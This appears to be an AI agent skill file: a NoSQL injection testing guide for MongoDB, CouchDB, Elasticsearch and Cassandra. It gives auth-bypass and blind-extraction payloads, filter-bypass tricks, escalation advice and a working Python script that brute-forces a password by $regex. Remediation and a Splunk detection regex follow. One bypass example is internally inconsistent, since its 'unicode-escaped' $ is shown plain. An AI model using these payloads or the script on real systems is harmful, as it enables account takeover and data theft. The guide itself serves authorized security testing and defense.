---
name: nosql-injection
description: "NoSQL injection testing. Use when user input reaches a NoSQL query — JSON bodies/params with operators, login or search on MongoDB/CouchDB/Elasticsearch, or JS evaluated in $where."
metadata:
  user-invocable: "true"
---

# NoSQL Injection

## Shortcut

- Find inputs that reach a document-DB query: login forms, search/filter params, JSON API bodies.
- Replace a value with an operator object. Auth bypass: `{"user":{"$ne":null},"pass":{"$ne":null}}` (or `user[$ne]=x&pass[$ne]=x` urlencoded).
- No direct output? Extract blind with `$regex`, brute-forcing a field char-by-char.
- If operators are filtered, try the bracket/urlencoded form, unicode-escaped `$`, duplicate keys, or `$where`/`$expr` JavaScript.
- Escalate: auth bypass -> admin login; blind `$regex`/`$where` -> dump password hashes/PII -> ATO.

## Mechanisms

NoSQL injection occurs when user input is concatenated into, or passed as a structured object to, a NoSQL query without validation. Unlike SQL, the payload is often a JSON/BSON **operator** (`$ne`, `$gt`, `$regex`, `$where`) rather than broken syntax, so classic quote-based tests miss it. Impact: authentication bypass, blind data extraction, and — where server-side JavaScript (`$where`, `mapReduce`) is enabled — logic abuse and DoS.

### Types of NoSQL Injection [added]

- **Operator injection**: inject query operators (`$ne`, `$gt`, `$in`, `$regex`) where a scalar is expected.
- **Authentication bypass**: operators make the credential check always-true.
- **Boolean-based blind**: infer data from true/false response differences (`$regex` prefix matching).
- **Time-based blind**: infer data from delays via server-side JS (`$where` with a sleep) — where enabled.
- **JavaScript injection**: break into a `$where`/`mapReduce`/`$accumulator` JS context and run arbitrary JS logic.
- **Syntax injection**: in string-built queries (not just JSON), break the query/JS string with quotes/operators.
- **Aggregation-pipeline injection**: inject stages/operators (`$lookup`, `$group`, `$function`) into a pipeline.

```mermaid
graph TD
    NoSQLi[NoSQL Injection] --> Op[Operator Injection]
    NoSQLi --> Blind[Blind / Inferential]
    NoSQLi --> JS[JavaScript Injection]
    NoSQLi --> Syn[Syntax Injection]

    Op --> Auth[Auth Bypass $ne/$gt/$in]
    Blind --> Bool[Boolean-based $regex]
    Blind --> Time[Time-based $where sleep]
    JS --> Where[$where / mapReduce / $function]
    Syn --> StrCtx[String-built query / JS eval]

    style NoSQLi fill:#b7b,stroke:#333,color:#333
    style Op fill:#afd,stroke:#333,color:#333
    style Blind fill:#9f9,stroke:#333,color:#333
    style JS fill:#f99,stroke:#333,color:#333
```

### Database Targets [added]

- MongoDB (most common; BSON operators, server-side JS)
- CouchDB / Cloudant (Mango `selector` queries)
- Elasticsearch (Lucene / `query_string`)
- Cassandra (CQL — SQL-like, limited injection)
- Redis (command injection via CRLF in values, not query injection)

## Hunt

### Recon Workflow

- Map inputs that hit a NoSQL backend: login, search, filters, sort, REST/JSON APIs, GraphQL resolvers.
- Fingerprint the datastore: errors mentioning `MongoError`, `CastError`, `E11000`, `couchdb`, Lucene/`query_string` parse errors.
- Collect parameters (waybackurls/gau + Arjun for hidden ones), then fuzz each with operator payloads.

### Identification Techniques

- Submit an operator in place of a value and compare behavior:

  ```
  {"$ne":null}        [$ne]=x        {"$gt":""}        {"$regex":".*"}
  ```

- Operator parsing confirmation:

  ```
  pass[$regex]=.*     # returns the authenticated response -> operator parsed
  ```

- **Detection probes & expected results**:
  - `{"$ne":null}` / `[$ne]=x` in a value -> login success or a changed/larger result set = injectable.
  - A field compared with `$gt`/`$lt` that changes the result count = operator honored.
- **False positives**: an app that stringifies the object (stores literal `[object Object]`, or the value `"$ne"`) is **not** injectable. Confirm the operator actually changed query behavior (auth bypass or differing result count), not just a 200.

### Advanced Testing Approaches

- **Boolean-based blind** (observe differing responses):

  ```
  username[$ne]=x&password[$regex]=^a
  username[$ne]=x&password[$regex]=^b
  ```

- **Time-based blind** via server-side JS (where `$where` is enabled):

  > WARNING (can degrade the DB): a `sleep()` in `$where` runs per-document and can stall the server. Safe alternative: use a tiny delay (e.g. `sleep(300)`) and few documents to confirm the oracle, prefer boolean `$regex` extraction for bulk, and get scope approval before looping.

  ```
  {"username":"admin","$where":"sleep(300)"}        # confirm oracle only
  {"$where":"if(this.password[0]=='m'){sleep(300)}"}
  ```

- **JSON operator / GraphQL pivot**: send operator objects inside GraphQL filter arguments or REST filter/sort params.

## Bypass Techniques

### WAF / Filter Bypass

- Operator blocked in JSON body -> use the **bracket/urlencoded** form:

  ```
  user[$ne]=x&password[$ne]=x
  login[$regex]=^adm&pass[$ne]=x
  ```

- **Unicode-escaped `$`** in JSON so filters miss the operator key: `{"$ne":null}`. [added]
- **Duplicate keys** — last occurrence wins in many parsers (bypass a check on the first value):

  ```json
  {"id":"10","id":"100"}
  ```

- **Keyed filtering / stripped operators** -> aggregation-pipeline injection (`$lookup`/`$group`/`$function`) or error-based extraction (SensePost research).
- **Type juggling** [added]: send `id[]=x` (array) or `id={"$ne":1}` where a string is expected to change parsing.
- **Case/charset** [added]: some validators only block lowercase `$where`; MongoDB operator names are fixed, but surrounding filters may be case-sensitive.

## Vulnerabilities

### MongoDB

- **Login bypass** (operators force always-true):

  ```json
  {"username":{"$ne":null},"password":{"$ne":null}}
  {"username":{"$gt":""},"password":{"$gt":""}}
  {"username":{"$in":["admin","root"]},"password":{"$ne":""}}
  ```

- **Blind extraction** via `$regex` (length, then characters):

  ```
  password[$regex]=.{8}                   # length probe
  password[$regex]=^m   ->  ^md  ->  ^mdp # char by char
  {"username":{"$eq":"admin"},"password":{"$regex":"^mdp"}}
  ```

- **JavaScript execution** via `$where` (arbitrary JS evaluated per document; often disabled in modern/Atlas configs):

  ```json
  {"$where":"this.password.match(/^m/)"}
  {"$where":"this.username=='admin' && this.password.length==8"}
  ```

- **Aggregation / `$function`** [added] (MongoDB 4.4+ server-side JS in pipelines):

  ```json
  {"$group":{"_id":{"$function":{"body":"function(){return 1}","args":[],"lang":"js"}}}}
  ```

### CouchDB / Cloudant [added]

- Mango `selector` injection — operators mirror Mongo:

  ```json
  {"selector":{"password":{"$gt":null}}}
  {"selector":{"_id":{"$gt":null}}}         # dump all docs
  ```

### Elasticsearch [added]

- `query_string` / Lucene injection into a search param:

  ```
  q=admin) OR 1=1 OR (role:*
  {"query":{"query_string":{"query":"* OR password:*"}}}
  ```

### Cassandra (CQL) [added]

- CQL is SQL-like; string-built queries allow classic breakouts (limited — no UNION/stacked by default):

  ```
  ' OR '1'='1
  name='x' ALLOW FILTERING --
  ```

### Context-specific

- **Search / filter / sort params** that map to a query object.
- **REST API JSON filters** (`{"filter":{"field":{"$ne":null}}}`).
- **GraphQL resolvers** passing filter args straight to the DB.
- **Second-order**: stored value later used unsafely in a `$where`/aggregation.

## Chaining and Escalation

- **Auth bypass -> admin login** -> full application compromise; demonstrate by logging in without valid creds.
- **Blind `$regex`/`$where` -> credential/PII dump** -> account takeover; extract one credential as proof (don't dump the whole collection — pull 5-10 records to show impact).
- **`$where`/`mapReduce` JS** -> server-side logic abuse, DoS (heavy JS), and info disclosure of document internals.
- **Pivot**: leaked tokens/keys from extracted documents -> lateral movement into other services.

### Blind extraction script

```python
import requests, string
u = "http://target/login"
pw = ""
while True:
    for c in string.printable:
        if c in "*+.?|\\": continue
        p = '{"username":{"$eq":"admin"},"password":{"$regex":"^%s"}}' % (pw + c)
        r = requests.post(u, data=p, headers={"content-type": "application/json"})
        if "OK" in r.text:          # adapt to the app's success marker
            pw += c; print(pw); break
    else:
        break
```

## Methodologies

### Tools

- **NoSQLMap** — automated MongoDB/CouchDB enumeration & injection: `python nosqlmap.py` (interactive; set target host/port/URI, choose NoSQL injection / web app attack).
- **Burp-NoSQLiScanner** — Burp extension that flags NoSQL injection.
- **Burp Suite** — manual operator tampering in Repeater/Intruder (switch body between JSON and urlencoded bracket form).
- **mongoaudit / mongo shell** — post-access enumeration of an exposed/compromised instance.
- **ffuf/Arjun** — discover hidden filter/sort params that accept operators.

### Testing Methodology

1. **Identify entry points**: login, search, filter/sort, JSON bodies, GraphQL args, headers/cookies parsed as objects.
2. **Fingerprint the datastore** from errors/behavior.
3. **Operator test**: inject `$ne`/`$gt`/`$regex` (JSON and bracket forms); confirm behavior change, filter false positives.
4. **Auth bypass**: try the always-true operator payloads against login.
5. **Blind extraction**: `$regex` length then char-by-char; script it.
6. **JS context**: test `$where`/aggregation if available (mind DoS warning).
7. **Escalate & report**: prove with an unauthenticated login or one extracted secret.

### Cheatsheet by Engine

```
# MongoDB operators
$ne  $eq  $gt  $gte  $lt  $lte  $in  $nin  $regex  $exists  $where  $expr  $or  $and

# Auth bypass (JSON / urlencoded)
{"u":{"$ne":null},"p":{"$ne":null}}        u[$ne]=x&p[$ne]=x

# Blind char extraction
p[$regex]=^<prefix>        {"p":{"$regex":"^<prefix>"}}

# JS (if $where enabled)
{"$where":"this.p.match(/^<prefix>/)"}

# CouchDB Mango
{"selector":{"_id":{"$gt":null}}}

# Elasticsearch
{"query":{"query_string":{"query":"* OR field:*"}}}
```

## Remediation Recommendations

- **Type-check & cast input**: reject objects where a scalar is expected (e.g. ensure `username`/`password` are strings before querying).
- **Use a schema/validator**: Mongoose schemas, JSON Schema validation at the API gateway; `mongo-sanitize` / `express-mongo-sanitize` to strip `$`/`.` keys.
- **Disable server-side JavaScript**: set `security.javascriptEnabled: false` (or `--noscripting`) so `$where`/`mapReduce` can't run.
- **Parameterize / use the driver's query builder**; never build query strings by concatenation.
- **Least privilege**: app DB user limited to needed collections/operations; separate read/write roles.
- **Disable `$where`/`$function`** in app queries; prefer typed comparison operators only.

### Detection & Monitoring (Logs/SIEM) [added]

Detect operator objects and JS markers in request bodies/params, and query-shape anomalies in DB logs.

**Splunk** (operator/JS markers in web traffic):

```spl
index=web sourcetype=access_combined
| regex _raw="(?i)(\$ne|\$gt|\$lt|\$regex|\$where|\$in|\$nin|\$func|%24ne|%24where|\\\\u0024|\"\$)"
| table _time, src_ip, uri, http_content_type, status
```

- Alert on MongoDB profiler/`$where` usage from application queries (should normally be zero).
- Flag login endpoints receiving non-string `username`/`password` types, and bursts of `$regex`-shaped requests (blind extraction).

### Compliance & Regulatory Context [added]

- **OWASP Top 10 2021**: A03:2021 — Injection.
- **OWASP ASVS 4.0**: V5.3.4 — parameterized/safe queries; V5.1 input validation.
- **PCI DSS 4.0**: Req 6.2.4 — protect against injection attacks.
- **NIST 800-53**: SI-10 (Input Validation).
- **CWE-943**: Improper Neutralization of Special Elements in Data Query Logic (and CWE-89 family).

### Threat Intelligence Integration [added]

- **MITRE ATT&CK**: T1190 (Exploit Public-Facing Application).
- **CISA KEV**: track actively-exploited NoSQL/datastore CVEs; confirm the deployed DB/driver version isn't listed.
- Monitor GitHub Security Advisories for the ODM/driver (mongoose, pymongo, express-mongo-sanitize bypasses) in the target stack.

## References

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05.6-Testing_for_NoSQL_Injection
- https://sensepost.com/blog/2025/nosql-error-based-injection/
